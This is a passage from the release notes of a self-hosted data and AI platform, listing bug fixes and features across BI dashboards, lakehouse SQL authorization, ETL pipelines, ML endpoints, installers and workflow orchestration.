  (R247). A grantee keeps the restrictions along with the access (R235).
- **Secrets.** A secret replaced mid-run is no longer stored in clear, and a
  node preview's output is scrubbed (R292). A pipeline's log no longer carries
  secrets (R253). Leaving a secret field blank keeps the stored key (R254).
- **Budgets.** Per-agent spend limits are enforced (R294). A cap typed as 2500
  is stored as $2,500 (R293). An unpriced call no longer counts as free.

### Work that is no longer lost

- **A session refresh no longer puts the saved copy back over unsaved
  work.** That was true in twenty-one places (R125), and in the dialogs and
  forms a refresh refilled or emptied (R215, R217–R221).
- **Editors know what is unsaved,** and ask before a link or a closed tab
  drops it. This covers pipelines, workflows, swarms, SQL and semantic models,
  BI reports, dashboards, notebooks, MCP servers and the profile
  (R268–R282).
- **Two tabs on one object no longer undo each other.** A save carries the
  version it edited, and a stale one is refused, with an explicit "Overwrite
  with mine". This covers notebooks, BI reports, SQL and semantic models,
  pipelines, swarms, workflows and MCP server source (R283–R290, R303).
- **One press is one action:** a double Enter creates, runs or mints once
  (R207, R211–R214, R216).

### Runs, jobs and endpoints that end the way they say

- **A cancel holds.** Each of these ran on and recorded success; each now
  stops:
  - an ETL run cancelled while its sandbox started (R307);
  - a training job cancelled while its workers started (R308);
  - a swarm run cancelled while the server was executing it (R309).
- **Warm ML endpoints.** A Stop pressed while one starts now holds (R311).
  Neither the idle reaper nor a redeploy undoes another's start (R314).
  Production traffic is answered only by a version someone promoted (R251).
- **Two writers, one record:**
  - a data incident acknowledged as its monitor resolved it stays resolved,
    and a failure that lands as you resolve one opens a new incident (R312);
  - two syncs of one knowledge-base source no longer run together, and the
    second no longer reports a sync that worked as failed (R313);
  - a poll no longer writes over a stored result (R295).
- **Nothing stays "running" for ever.** Runs, builds and crawls that finished
  but stayed "running" now finish. Schedulers that reported success over their
  own failures report the failures.

### Failures that say so

- **A button that fails says so.** Sixty-eight could fail in complete
  silence; each now says what went wrong (R245, R263).
- **A failed read is not an empty list.** "No agents yet" was shown over nine
  agents the page could not read. "Upload data first" and "Everything is
  running" were shown over reads that had failed. Each page now says the read
  failed.
- **A capped list is not a total.** Pagers, counts and charts that presented a
  first page as the whole now read the rest, or say where they stopped.
- **"Not signed in" only when you are not.** It was also shown when the check
  itself failed (R297, R298), and "Report not found" when a report could not
  be loaded (R296).

### Data that stays what it was

- A CSV with a NUL character imports, and editor text with one saves (R300,
  R301).
- The browser's and the server's SQL engines agree on time zones and dates
  (R195–R197). A chart reads a timestamp with no offset as UTC (R196).
- Publishing to Iceberg works without CREATE TABLE AS, and a replace never
  leaves the name empty (R181, R182). A SQL model's build replaces only what
  it built (R178).
- A freshness monitor on a text column says the column is not a timestamp,
  instead of blaming the data (R238).
- Cost reads the same on every page, so a priced call never reads as free
  (R202).

### Earlier in this release

**A pass over the lakehouse, ETL and ML halves, looking for the places where a
control was offered and did not do what it said.** Seven of them; each was
found by running the thing rather than reading it, and each is described in
full in its own commit.

### Verified AI answers

- **The analyst's written answer is checked the same way an insight card is.**
  Every natural-language question produces one, which makes it the busiest
  place the product turns data into prose. It already computed its own facts —
  added after it once reported "approximately $1.4M" against a true total of
  $704,186 — but nothing verified what came back. Now every numeral is matched
  against the result, with one named retry and a disclosure for anything that
  survives.

  Figures the writer was **given** count as grounded. An analyst answer is
  handed a facts block stating things a row simply does not contain — how many
  distinct identifiers, how many rows of how many the engine returned — and is
  told to use them. Admitting only row values would have flagged the model for
  obeying its instructions, which is the fastest way to make a warning worth
  ignoring.

- **A visual's title is now checked against its query.** The planner names a
  chart before it knows what the query will return, and the two drift: a chart
  titled "Top 5 Products by Sales" drew fourteen bars because its SQL carried
  no `LIMIT`, and one titled "Top 10 Customers" drew twelve because the bar
  race caps its own frame. A title promising N over a query that returned more
  now takes the N it promised — only when the query sorted, since the first
  five of an unordered result are an arbitrary five — and a bar race is told
  the N its title claims. A promise the data cannot meet is disclosed instead:
  "Top 5 Regions by Revenue — The data has 3 rows, not 5."

- **Every figure an insight card states is now checked against the data before
  the card is shown.** Handing the model computed facts made an invented number
  less likely; nothing made it impossible, and a card headed "What the data
  shows" has to be right rather than probably right. Each numeral in the
  generated prose is matched back to a row value, a computed total, range or
  mean, or a share. A figure that matches nothing gets one rewrite naming it
  explicitly, and anything that survives that is disclosed to the reader rather
  than shipped silently.

  Rounding is what makes this hard, and the rule is that **the tolerance comes
  from the precision the writer chose**: "$1.0M" claims only that the value
  rounds to 1.0M, so it admits ±50,000, while "410,379.26" is held to ±0.005.
  A fixed fuzz would either wave through a wrong figure or reject a correct one
  depending on magnitude — and the margin matters, because the 19% that started
  this was only 0.9 away from the true 18.1%.

  Deterministic: no model call, no cost, the same verdict every time. The model
  proposes, the check decides — the same split the insight sweep already uses.

- **A query that caps itself now says so.** An AI-generated widget titled
  "Revenue by Region" ended its SQL `ORDER BY total_revenue DESC LIMIT 1`, and
  the insight card then wrote that AMER was "100% of the total revenue" and
  that "there are no other regions contributing" — sentences that are true of
  the one row the widget holds and false about the business, with every figure
  in them verifying. A trailing `LIMIT n` now produces a PARTIAL caveat in the
  facts instead of shares, and the shares are withheld from the checker too, so
  a "100%" written against a capped result is caught rather than grounded.

### BI dashboards and reports

A pass over the BI half — 25 visual types over a series whose every value was
known in advance, then the AI features on top. Five of the six fixes are one
sentence: a value the query returned is not a value a person can read.

- **Maps take ISO country codes.** A column of alpha-2 codes — the ordinary way
  country data is stored — matched TWO of the 280 assigned codes, and `GB`, the
  real code for the United Kingdom, drew nothing. Alpha-2 now resolves through
  `Intl.DisplayNames` and the numeric form through the atlas's own feature ids,
  which ARE ISO 3166-1 numeric: **171 of the bundled atlas's 177 countries**
  now resolve from a code, up from 2. Two aliases that had always pointed at
  shapes the atlas cannot draw were removed.

- **A date axis on AUTO no longer prints epoch milliseconds.** A chart whose
  SQL returns a real timestamp — which is every chart the AI writes — drew its
  axis as `1667260800000`. "Auto" now picks the finest grain whose labels fit
  and relabels in place: an explicit grain is a request to reshape the data —
  it sorts, sums and drops what will not parse — where auto only makes the
  axis readable, so no row moves, disappears or changes value. (A bar chart
  still combines equal categories afterwards, as it always has, so daily rows
  labelled by month do total per month.)

- **A report preview shows what the PDF will print.** The preview rendered
  `410379.26499999943` where the exported PDF rendered `410,379.26`, and a date
  column read `1640995200000` in both. One cell formatter now serves both
  surfaces, and a table column is typed from its values first — dates print as
  dates, with every row keeping its own, because a table is a list somebody
  checks a row of.

- **An AI insight card no longer does its own arithmetic.** One reported
  regional shares of 48%, 39% and 19% — three shares of one total that sum to
  106%. Totals, ranges and shares are now computed over every row and handed to
  the model as authoritative facts, which also fixes a quieter gap: the prompt
  sends 30 rows, and the card speaks about the whole result.

- **Both AI generators can now be pointed at a warehouse or the built-in
  lakehouse.** "Generate Entire Dashboard" and the paginated-report planner
  offered local datasets only, which made them the one place in BI that could
  not see the lakehouse the dashboards around them were already querying. They
  now share one source resolver, and it is careful about the things that
  quietly assume local: semantic models and saved metrics are keyed to local
  dataset ids, so a warehouse source carries neither rather than applying one
  table's definitions to another's columns; a schema that is still loading, a
  connection that is broken and a warehouse with no tables each say something
  different; and a connection that disappears mid-dialog refuses instead of
  falling back to local data. Each generated widget records the connection it
  queried, so refresh and drill-through return to it.

  The report editor's own route also had to be wired: it handed the generator
  an empty warehouse list and a `runSql` that threw "A report generates from
  local datasets", so the picker had nothing to offer there no matter what the
  dialog did. It now loads connections, fetches schemas lazily, and runs a
  report block's SQL at the widget row cap rather than the workbench's 50-row
  preview cap.

- **The ontology's AI step gets a deadline sized to the job.** Building one over
  21 lakehouse tables refused at 60 seconds and fell back to heuristic labels
  with zero relationships. The deadline scales with the requested completion
  cap and this call named none, so the largest generation in the product had
  the clock of a one-line SQL step.

### Lakehouse

- **A write is now authorized for what it READS, not only for what it writes.**
  `CREATE TABLE mine.copy AS SELECT * FROM finance.salaries` was checked
  against `mine` alone: DuckDB refuses to serialize any non-SELECT statement
  to JSON, so the AST walk that authorizes a SELECT's schemas had nothing to
  walk and the read side of a write went unchecked. Writes now have their read
  set recovered by a position-based scanner (a table reference is one that
  follows `FROM`/`JOIN`/`INTO`/`USING`/`UPDATE`/`TABLE`/`VIEW`), every schema
  it names is authorized, and a write that reads a table carrying a security
  policy is refused rather than silently bypassing the policy.
- **The comment stripper knows what a string is.** The stripper that runs
  before every statement executes was two regexes that did not: `SELECT 'A--B'`
  was cut to `SELECT 'A` and refused as an unterminated literal, and
  `SELECT '/*' AS a, '*/' AS b` quietly became one column with no error at all.

### ETL

- **Run parameters reach a visual pipeline.** They were validated, pinned on
  the run row, shipped to the sandbox and handed to `entrypoint(inputs)` —
  which passed them to a `_tick` that never read its argument. A backfill
  dialog that calls itself "the standard way to backfill a window" re-ran the
  window and read exactly what the pipeline always reads. A field may now carry
  `{{params.NAME}}`, optionally with a default (`{{params.day|2026-01-01}}`),
  in a source path, an HTTP URL, a filter expression and a SQL step. A field
  with no reference compiles to the literal it always compiled to.
- **Auto-ingest and a row cursor can no longer share one source.** They are two
  cursors competing for one state slot: the first run looked perfect and the
  second died inside `json.loads` with a message nobody could map back to "you
  turned on two switches". Refused at compile, naming the node and the column.
- **A preview no longer consumes a CDC source.** Previewing a change-data-
  capture source created the replication slot and drank the initial snapshot,
  so the first real run found the slot already there, skipped the snapshot and
  reported success having loaded none of the table's history.
- **Pressing Run on a graph the editor refused says why.** The answer was
  "Pipeline has no code to run" — true, and useless: it reads like the pipeline
  is empty. The stored graph is recompiled so the run repeats the sentence the
  canvas showed.

- **A quality gate's row-count rule no longer offers to drop rows.** The
  severity dropdown offered "Drop bad rows" for every check. A frame that is
  too short has no offending rows to remove, so the generated code aborted the
  run — correctly — while recording `severity: 'drop'` in the run's quality
  metric, leaving a record that said rows had been dropped. The option is gone
  for that check in the editor, and both emitters record what they did.

- **A caught-up stream no longer fails on every quiet tick.** A Kafka source
  with no new messages returns zero rows and only its five `_stream_*` metadata
  columns — never the payload's — so the next step raised `KeyError` instead of
  producing an empty result. On a schedule that was a failure every interval
  once the backlog drained; on a continuous pipeline, every rollover. Row-wise
  steps now skip an input with no rows and keep its shape, in both the run
  compiler and the preview compiler. `union` and a custom Python step are
  exempt: what "no rows" means there is the author's call.
- **A failed access check no longer reads as a refusal.** `accessibleSchemas`
  dropped the error from its query and returned an empty list, so a database
  blip became "this account can reach no schema at all" — which five callers
  report as a permissions verdict ("no access to lakehouse schema X — it
  doesn't exist, or nobody shared it"), each inviting the reader to grant
  access they already have. Caught on a live run: a pipeline wrote a lakehouse
  table, and a later run of the same pipeline was refused for having no access
  to the schema it had just written.
- **"Add rename" adds a rename.** One of the fifteen transform kinds could not
  be configured from the canvas at all: the button did nothing. A rename is
  stored as `{from: to}`, and the editor derived its rows from that map — so a
  new row with no source column yet had no key to be stored under, was dropped
  on the way out, and vanished before it rendered. The draft list now lives in
  the editor and only complete pairs are saved; the node panel is keyed by node
  so a half-typed row cannot follow the reader to the next node.
- **A preview says why it cannot run, instead of dying in a container.** The
  preview compiled the graph up front — for exactly this reason — but resolved
  its credentials and egress from inside the sandbox, so a bucket that was
  never picked, a secret that is not set or an unreachable host came back as
  `500 Internal Server Error` on the runtime's source route, wrapped in a
  Python traceback. It resolves both before starting anything.
- **An HTTP node that points somewhere the sandbox cannot reach says so, before
  a container starts.** Stream sources had that pre-flight check from the
  start; the HTTP API source and the reverse-ETL HTTP target — the two most
  likely to point at something new — did not, and failed instead with a
  forty-line urllib3 `ProxyError` ending in `Tunnel connection failed: 403
Forbidden`, naming no host and never mentioning an allow-list. The same
  check now covers all of them, and it judges reachability the way the proxy
  does: a leading dot covers a domain and its subdomains (the exact-match
  version refused subdomains squid would have admitted), and the hosts that
  bypass the proxy entirely — the app itself, `localhost`, in-cluster
  suffixes — count as reachable rather than being dropped by an ACL
  normaliser that insists on two labels.
- **Adding a node continues from the one you are on.** Every added node used to
  land on a fixed column, unconnected, so a ten-step pipeline meant nine drags
  between 8px handles over nodes that began overlapping at the seventh. The
  rules are the compiler's own — a source is never chained into, a target
  never chained from — so an automatic edge cannot build a graph that will not
  compile.
- **Every node kind is now compiled by the suite, on both engines.** The tests
  named "compiles every source type" and "compiles every transform type"
  covered six of eleven sources and seven of fifteen transforms. The
  replacement is keyed on the config type unions, so adding a node kind stops
  type-checking until it has a row: 52 cases across both emitters, each one
  compiled by a real interpreter, plus every write mode, table format and file
  format. Spark's two gaps (Iceberg, merge into a database) are asserted as
  refusals in words.
- **`orders.json`** joins the sample datasets — the same 308 rows as
  `orders.csv` in the envelope a paginated API returns — so the HTTP API
  source is demonstrable on a fresh install with nothing to set up.
- **The SQL transform runs on DuckDB.** It went through ibis, whose
  requirement was unpinned, so every new sandbox installed whatever ibis had
  released most recently — and ibis 12.0.0 against the runtime's pandas 3.0.5
  fails on the statement it generates to MATERIALISE the frame, before the
  query is ever seen: `ParserException: syntax error at end of input`. One of
  the fifteen transform kinds was broken on a fresh install. DuckDB registers a
  pandas frame natively and is already in the image, so the fix removes a
  dependency rather than freezing one.
- **The product can read back what the product just wrote.** dlt gzips text
  output, so an object-storage target writes `<load>.jsonl.gz` and
  `<load>.csv.gz` — and three separate places assumed the file was called
  `.ndjson`/`.csv` and contained text. The catalog globbed
  `finance/x/*.ndjson` over a folder holding `*.jsonl.gz`, which is the
  catalog's join key, so **Query data** answered `IO Error: No files found that
match the pattern`, an ETL catalog-asset source resolved to nothing, and
  mounting the bucket as a lakehouse schema silently skipped the dataset. The
  row estimate counted newlines in gzip BYTES, turning a 52-row exception
  report into a confident, plausible 10. And the object-storage source opened
  the key raw, so a pipeline reading another pipeline's output died with
  `UnicodeDecodeError: … byte 0x8b` — the medallion pattern the bundled sample
  demonstrates. Every one of them now goes by the extension the file actually
  carries, and what dlt names its files was measured against dlt 1.30.0 rather
  than assumed, because assuming is how this happened. The glob a RUN reports
  moved with them, since `catalog_lineage` joins on that string and fixing only
  the crawler would have traded a broken query for a broken lineage edge.
- **The New pipeline dialog keeps no draft across dismissals.** Dismiss it with
  a template selected and the tile is still highlighted when it reopens — and
  the tile toggles, so clicking the one you want deselects it and the pipeline
  is created from the blank starter graph under the name you chose for the
  sample. Two nodes where the sample has ten, with nothing to say so. Radix
  unmounts the dialog's content but not the component holding its state, so
  `open` alone reset nothing; the create path already cleared both fields.
- **A compiler fix now reaches the pipelines that already exist.** The
  generated program is a cache of the graph, not the definition of it — and a
  run executed the cache. `source_code` is written by whichever compiler was
  running at the last save, and the editor recompiles only on save, where the
  button is disabled when nothing has changed. So an upgraded deployment went
  on running the previous release's program, one pipeline at a time, until
  somebody edited each for some other reason; the runs kept succeeding and
  nothing said why they were different. Caught twice in one sitting by fixes
  that had already shipped: the SQL step's move off ibis did not reach a
  pipeline created before the rebuild (nor did its requirements, so pip went on
  installing ibis), and a corrected target fqn left a pipeline created twenty
  minutes earlier reporting the old one — a lineage edge pointing at a filename
  that does not exist, next to a catalog asset that was right. A visual
  pipeline's graph is now recompiled at run start, for the engine that run
  uses, and its packages derived from the same graph; a graph the current
  compiler refuses stops the run with the compiler's own sentence rather than
  running a program built from rules it now fails. A code pipeline's source and
  its hand-typed requirements are untouched.
- **A node you did not finish configuring is refused by name.** A Platform
  dataset source whose picker was never opened saved, ran, and died inside the
  sandbox with `requests.exceptions.HTTPError: 404 Client Error: for url:
http://agentswarms:8080/api/notebook/runtime/source` — the app's own internal
  API, named as though it were the problem, with nothing tying it back to the
  node or the empty field. Targets have been refused by name for as long as
  they have gone through the identifier check ("Lakehouse table must be a valid
  identifier … got ''") and the bucket check ("Node “Reconciled” has no
  bucket selected"); sources and transforms got it only where a field happened
  to pass through one of those, and everything else reached pandas, requests or
  DuckDB and failed in that library's vocabulary. Now every required field is
  checked at compile with a sentence that names the node: a source with no
  dataset, file, URL, code, lakehouse table, connection, table or query; a
  filter with no expression, a select with no columns, a derive with no name or
  expression, a sort with no columns, an aggregate with no group-by or no
  aggregations, a join with a key on one side only, a SQL step with no query.
  Fields whose emptiness MEANS something are deliberately left alone — a rename
  with no pairs is a no-op, a dedupe or a fill with no columns means every
  column — because refusing those would be inventing a rule rather than
  reporting one. Both engines get it from one list: the Spark compiler already
  validates through the pandas compiler for exactly this reason. One of these
  turns a run that used to SUCCEED into a refusal, deliberately: a select with
  no columns emitted `df[[]]` and loaded a frame with no columns at all, which
  is a wrong answer delivered quietly rather than an error.
- **A reverse-ETL target on an unusual port says the proxy refused it, before a
  container starts.** Kernels have no direct route out; every request goes
  through the egress proxy, which denies a port outside `Safe_ports`
  (80, 443, 9000, 19000) before it ever looks at the domain. Found live: a
  target pointed at an allow-listed host on `:8099` failed with a bare
  `403 Client Error: Forbidden for url: http://…:8099/hook`, which reads as the
  endpoint saying no. The allow-list under Admin → Developer runtime covers
  HOSTS; nothing covered ports, so the one rule that could refuse a perfectly
  configured node was invisible until it fired, in a library's words, from
  inside a container. The pre-flight now names the node, the port and the
  allowed set — and HTTPS to anything but 443 gets its own sentence, because
  `http_access deny CONNECT !SSL_ports` is a separate denial with an identical
  symptom. The app's copy of the port list is checked against
  `deploy/notebooks/egress/squid.conf` by a test that parses it, so the two
  cannot drift in either direction.

### ML

- **The decision threshold applies on a warm endpoint, not only a cold one.**
  The batch path sent the version's threshold and positive label with every
  request; the warm path — the one a deployed endpoint uses, and the one under
  every latency claim — sent neither, so a model whose operating point had been
  deliberately moved reverted to argmax the moment it was deployed. The scorer
  now takes both per request, and a shadow deployment is mirrored with the
  primary's line so the comparison is like for like.

- **Promote-when-better no longer picks the noisier anomaly detector.** An
  anomaly model's primary metric is `anomaly_rate`, the share of rows the
  detector flagged; it was not marked lower-is-better, so "is the candidate
  better" read as "does it flag MORE rows" and a nightly retrain installed
  whichever version was noisiest. The trainer had already written
  `higher_is_better: False` on its own leaderboard row, so the two halves
  disagreed in silence. The rate describes the fit rather than scoring it, so
  it now decides nothing: production is kept and the notification says why. The
  schedule dialog's promote-when-better box is disabled for that task with the
  reason in place of its label, so the refusal does not leave a control that
  ticks and never fires.

- **"Explain this answer" is not offered where there is no answer to give.**
  A recommender's prediction comes from which items other users chose
  together, not from the row's own columns, and its scoring path returns
  before either explanation branch — so ticking the box produced a prediction
  with a null explanations field and no word about the absence. The control is
  gone for that task, and the program now says why for every other caller.
- **The trainer program is compiled as Python by the suite.** It is a
  2,000-line module carried as a TypeScript string, and every other test of it
  reads substrings out of that string — which is how an unbalanced quote
  reaches a sandbox and dies at import. Added after exactly that happened while
  writing the fix above.

### Email

- **Nothing about email requires a Resend account.** SMTP was supported and
  worked; the documentation, the `.env.example` and the settings copy all
  described Resend as the way email is sent, so a self-hosted install read as
  needing a third-party account to invite a user.

## 1.5.0 — 2026-09-17

**The platform grew a data half that runs itself, and an install that brings
all of it.** A hundred and eight commits since 1.4.0: every service on every
install with nothing left opt-in, workflows as one graph over four separate
clocks, a transformation layer over the lakehouse, Delta Sharing, SCIM, column
level lineage, exactly-once streaming, a Spark engine for pipelines, and a
dashboard that opens on what the deployment is doing rather than on a list of
features. **Fifty-three migrations** — run `npx supabase db push` after
pulling.

### Every service, on every install

- **There are no compose profiles any more.** `docker compose up -d --build`,
  `bash scripts/setup.sh`, `setup.ps1` and `setup-k8s.sh` each install the whole
  product: the Office renderer, the JS sandbox, the Developer-workspace Python
  runtime and its egress proxy, the lakehouse catalog, the vector store, the
  feature store, the Spark cluster — and a **MinIO object store**, which is new,
  because a lakehouse catalog with nowhere to write its Parquet is a lakehouse
  that fails on its first table. About 5 GB of images and roughly 8 GB of RAM
  (docs/SYSTEM_REQUIREMENTS.md).
- **Installed and wired, not merely installed.** `.env.example` and both
  installers now point the app at every service — `VECTOR_STORE=qdrant`,
  `FEATURE_STORE_URL`, `LAKEHOUSE_CATALOG_URL` and `LAKEHOUSE_S3_*`,
  `SPARK_CONNECT_URL` — and the installers generate the catalog password in the
  two places that must carry the same value. The Kubernetes installer applies
  the notebook and Spark manifests too, and writes the same wiring into
  `agentswarms-env`.
- **`--dev` gets the same product.** Every service publishes its port on
  loopback (the catalog on 55432, so a developer's own Postgres keeps 5432), and
  `setup.sh --dev` / `setup.ps1 -Dev` rewrite `.env` to reach them from the host.
- **The old flags still work and now do nothing.** `--all`, `--docgen`,
  `--notebooks`, `--sandbox`, `--lakehouse`, `--spark`, `--vectors`,
  `--featurestore` and their PowerShell twins are accepted so older notes and
  scripts keep running.
- **Nothing is "optional" on the status page either.** Every service in the
  monitoring catalogue is required, so a service that is not answering reads
  **Down** rather than a grey "Not running" that made an outage look deliberate,
  and every message that told somebody to start a profile now names the one
  command that starts everything.

### What a knowledge-base answer actually reads

- **A citation carries a document's best few chunks, whole, in reading
  order.** It was one chunk cut to 560 characters. Measured on a twelve-document
  policy corpus, that answered "what is the Gold Severity 1 response time" with
  "the excerpt does not include the table" against a document whose first chunk
  _is_ the table — the prose about the table outranked it and the collapse kept
  one. Now three chunks per document (`KB_CHUNKS_PER_DOCUMENT`), up to 1,600
  characters each (`KB_CITATION_CHARS_PER_CHUNK`), under a 12,000-character
  budget per turn (`KB_GROUNDING_MAX_CHARS`).
- **Hybrid retrieval is the default** for a collection that never saved
  retrieval settings (weighted 0.7 toward meaning). Semantic-only lost the
  exact-term questions — "Severity 1", "RTO", "HIPAA" — to paragraphs that
  merely resembled them. A collection that chose semantic keeps it.
- **Measured on the same set:** eleven of twenty right before, twenty of twenty
  after, at 2,400 prompt tokens a turn; thirteen tools enabled cost 10,400 a turn
  for the same answers; a 24-turn conversation stays flat at ~4,000 tokens
  under the 20-message window. Details in `docs/ADVERSARIAL_LOG.md` (R12).
- **An off-topic turn is not grounded.** Retrieval runs on every turn of an
  agent with a collection attached; below `KB_MIN_SIMILARITY` (0.3) on the
  best chunk, with no keyword hit, the model is told the search found nothing
  instead of being handed five documents to ignore. Measured: document
  questions 0.38–0.75, off-topic 0.10–0.32; the `kb_search` tool is never
  floored.
- **The SQL tool's table listing has a budget** (`SQL_TOOL_SCHEMA_MAX_CHARS`,
  4,000 characters): columns until it is spent, names after, `list_data_tables`
  for the rest. Fifteen tables of forty columns were 4,300 prompt tokens on
  every turn of every agent with the tool enabled — the largest single item of
  a thirteen-tool prompt. The Data & SQL page's assistant uses the same listing.

### The installers and deployment assets, verified and kept that way

- **`npm run check:infra`** (in the gate and in CI): every tracked shell script
  is executable and parses, the PowerShell installer parses, every compose
  profile is a flag of both installers and part of `--all`, the Kubernetes
  manifests' selectors, images, resource requests and secret references
  resolve, compose renders with and without `--profile all`, and every
  Dockerfile build arg is passed. `check:doc-commands` runs in CI too.
- **Found by it, fixed:** none of the six shell scripts was executable in git
  (`./scripts/setup.sh` was "Permission denied" on a fresh Linux or macOS
  clone); `setup.sh --help` had lost `--featurestore`; both installers said
  "six profiles" of seven. `setup-k8s.sh` and `setup.ps1` gained `--help` /
  `-Help`.
- **The runtime verifier** (`deploy/notebooks/test/verify-runtime.sh`) pointed
  its test kernel at the Docker host gateway even when the app runs in
  compose, where the kernel's network is internal and has no such route, and
  reported a healthy install as failing. It now mirrors the product's own
  callback URL. `docker build --check` is clean for all five Dockerfiles.

### The handbook, reorganised

- **Page families.** ML Models is an overview and five pages (Training,
  Predictions, Serving, Trust, Operations); Install & deploy is an overview and
  three (Configuration, Kubernetes, Operations). Sub-pages sit under their guide
  in the sidebar and show only while you are in the family.
- **A map under every long title**, a rail that lists only the subsections of
  the section being read, a hover anchor on every heading, back-to-top, and
  subsections in the BI page's AI Analyst section.

### Trained models reach agents, the canvas and the AI Analyst

- **An agent's ML tool says which models it may use.** Enabling ML
  Predictions showed an API-key field for a tool that needs none; it shows a
  model picker now (`agents.tools.toolConfigs.ml_model_names` — absent means
  every model the owner can reach, a list means exactly those), enforced
  server-side on every call.
- **Score by key.** The agent tool takes the model's key columns when the
  model is bound to a feature view and reads the features from the table the
  training read, instead of typing twenty feature values out of a
  conversation — the training–serving skew feature views exist to remove.
- **Score with model on the canvas.** A deterministic tool node scores rows
  without spending an LLM turn on the decision; the same rows score the same
  way on every run.
- **A prediction in the Playground is a table**, not the first 400 characters
  of JSON ending mid-probability.
- **The AI Analyst scores a step's rows with a trained model, and says it
  did**: a scored badge naming the model, a disclosure under the table (rows
  scored, version, headline metric, where the features came from, keys not
  found), ranking by the model's output done by the platform rather than in
  SQL, forecast steps for forecast models, model notes carried into the
  write-up, refusals rather than substitutions when a question names a model
  nobody has.
- **A model's health travels with it.** The latest drift reading or
  evaluation verdict reaches the agent's model list, the Playground panel and
  the analyst's badge and disclosure, so an answer can warn beside the number
  it cites.
- **A headless swarm step records its tool calls**, as the canvas already did
  (`swarm_run_steps.tool_calls` on scheduled runs), so the Swarm Traces page
  no longer shows a deployed run as if its agents never used a tool.
- **An analyst is three choices**: the reasoning model, the data, and the
  predictive models it may score or forecast with (`ai_analysts.ml_model_names`
  — null for any, a list for exactly those, empty for none), enforced on the
  server; the analyst page wraps and stays usable at 1000, 768 and 375px.
- **Seventeen findings from driving the analyst against seven models** are
  fixed and recorded (ADVERSARIAL_LOG R10 and R11; the new
  `docs/UI_TEST_RESULTS.md` keeps the before and after).

### Workflows: one graph over four separate clocks

- **Data & BI → Workflows orchestrates work that already exists.** A step is an
  ETL pipeline, a SQL model build, an ML schedule or a notebook; an arrow means
  _after_. Nothing new executes — the workflow decides **when**, and records
  what happened as one run instead of four unrelated ones.
- **Fan-out and fan-in, which a chain could not do.** A pipeline could already
  name models and schedules to start on success, but a chain is a _line_:
  "retrain only after BOTH the orders pipeline and the customers model have
  finished" was not expressible, and the workaround was to stagger cron times
  and hope. Independent steps now run at once, and a step with two arrows into
  it waits for both.
- **A failure skips its whole branch, and skipped is not a failure.** A step
  that never ran tells you nothing about itself, and folding the two together
  makes a run report say four things broke when one did. The skip is
  transitive, because leaving the rest pending would be a run that never ends.
  **Carry on if this step fails** reverses it for one step — for the one that
  refreshes a dashboard, not the one that loads the data.
- **A partial SQL model build counts as a failure**, because it means some
  models failed and the tables the next step is about to train on are stale.
- **The graph is pinned onto the run**, so editing a workflow never rewrites
  the history of what ran, and every step start is claimed with a conditional
  update so app replicas cannot double-start one.
- The canvas is the ETL builder's, so the gesture is the one operators know,
  and the run paints its state onto the same graph. Owner-only and audited.

### Workflows: fifteen kinds of step, and nothing left to type

- **Four kinds of step became fifteen.** Four is a demo. Alongside the ETL
  pipeline, model build, ML schedule and notebook there is now a **SQL
  statement**, a **data-prep flow**, a **swarm** (its published graph, not the
  draft), a **dashboard refresh** and a **data monitor** — plus an **HTTP
  request** and a **notification** for reaching outside, and four kinds of
  control flow the orchestrator owns itself: **condition**, **wait**,
  **approval** and **sub-workflow**.
- **Trigger rules, under Airflow's names.** `all_success`, `all_done`,
  `one_success` — an operator who knows one orchestrator should not have to
  learn a second vocabulary for the same three ideas. An `all_done` step is
  never skipped for an upstream failure, which is what makes a cleanup step
  possible.
- **Branching.** A condition takes the `true` or the `false` arrow; the canvas
  colours and labels them, and everything on the branch not taken is marked
  skipped, transitively.
- **Parameters, pinned onto the run.** A workflow declares them with defaults,
  a run may override any of them, and what it used stays readable after the
  defaults change. An unknown name is left **as written** rather than replaced
  with an empty string — a SQL statement that silently loses its date filter
  and scans all history is worse than one that fails visibly.
- **Retries in place.** A step keeps ONE row however many times it is tried, so
  it stays one line in the run view; the wait doubles and stops at an hour.
  Three ceilings, each for a different failure: the step's own, the workflow's,
  and the subsystem's.
- **`POST /api/workflows/run`**, with a bearer token minted per workflow, the
  plaintext shown once and a SHA-256 hash stored. "No such workflow", "no token
  minted" and "wrong token" all answer one undifferentiated 404, so a valid
  token for one workflow cannot enumerate the others. Rate limited globally.
- **Cron with a timezone**, alongside the coarse four. An expression that stops
  parsing takes that one workflow out of the schedule rather than wedging the
  sweep for everybody.

### Workflows: an audit trail, and a way out of a failed step

- **Six audit actions where there were none.** A database trigger already
  recorded the row changes — create, update, delete — but nothing recorded that
  a workflow had actually **run**, which is the whole point of an orchestrator.
  Now: run (with how it was triggered), run finished, run cancelled, token
  minted, token revoked, and **trigger denied**. The handlers deliberately do
  not re-emit the three the trigger owns; doing so wrote two rows per save with
  the same action name and different detail, which is worse for an auditor than
  either alone.
- **The audit trigger now watches the cron expression and the timezone.**
  It watched `schedule` but not `cron_expr`, so moving a workflow from "07:00 on
  weekdays" to "every minute" — or from `Europe/London` to `UTC`, which shifts
  every run by an hour — changed when work ran across the platform and left no
  audit row at all, because `schedule` read `cron` on both sides.
- **A run is audited in one place, not at each caller.** The event is written
  inside `startWorkflowRun`, so a run started by the scheduler, by the API or by
  a parent workflow is recorded on exactly the same terms as one somebody
  clicked. `trigger` is the column that tells them apart, and `api` means a
  bearer token was accepted for that workflow.
- **A refused bearer token reaches the workflow's owner.** The same class of
  signal as an embed or swarm API-key denial, and styled that way in the audit
  log. Nothing is written when the workflow does not exist — there is nobody to
  tell, and the caller learns nothing either way because the answer is the same
  undifferentiated 404. The presented token is never recorded, only whether it
  was wrong or never minted. The audit write does not block the refusal, so the
  two paths stay the same length.
- **A failed step is no longer a dead end with a UUID on it.** Each step in the
  run view links to where its work keeps its logs — a swarm step to its own
  trace, the rest to the page that owns the run, because only a swarm run has a
  page of its own and a link to a 404 is worse than no link. `target_run_id`
  had been carried in the DTO since the first version and never shown.
- **Ownership is checked twice, and now says so.** A step can only point at
  something you own; that is verified when the workflow is saved and again when
  it runs, because a pipeline can be deleted or transferred in between. The
  in-app documentation claimed changes were "written to the audit log" before
  any of them were — that sentence is now true rather than removed.

### Workflows: the editor asks for choices, not notation

- **A condition is assembled, not written.** It used to be a text box wanting
  `{{ params.full_refresh }} == true`. It is now two side pickers and a test
  said in words — _is_, _is not_, _is more than_, _is at least_. The stored
  string is unchanged, so a run record still reads as one small expression;
  what changed is that nobody has to produce it.
- **A parameter's value can no longer rewrite the comparison it sits in.** The
  expression used to be split into `left op right` _after_ the parameters were
